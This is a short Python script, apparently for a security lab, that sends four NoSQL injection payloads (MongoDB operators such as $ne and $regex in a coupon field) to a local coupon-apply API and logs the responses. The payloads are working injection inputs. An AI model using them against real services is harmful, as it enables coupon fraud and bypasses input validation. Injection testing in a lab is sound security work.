import requests
import json

# Target API endpoint (example - replace with lab endpoint if needed)
URL = "http://localhost:8888/api/coupons/apply"

# Sample payloads for NoSQL injection testing
payloads = [
    {"coupon": {"$gt": ""}},
    {"coupon": {"$nin": [1]}},
    {"coupon": {"$ne": None}},
    {"coupon": {"$regex": ".*"}}
]

def test_payload(payload):
    try:
        response = requests.post(URL, json=payload)
        return {
            "payload": payload,
            "status_code": response.status_code,
            "response_length": len(response.text),
            "response_preview": response.text[:100]
        }
    except Exception as e:
        return {
            "payload": payload,
            "error": str(e)
        }

def main():
    print("Starting NoSQL Injection Detection...\n")

    results = []

    for payload in payloads:
        result = test_payload(payload)
        results.append(result)

        print(f"Payload: {payload}")
        print(f"Status Code: {result.get('status_code')}")
        print(f"Response Length: {result.get('response_length')}")
        print("-" * 50)

    # Save results
    with open("results.json", "w") as f:
        json.dump(results, f, indent=4)

    print("\nResults saved to results.json")

if __name__ == "__main__":
    main()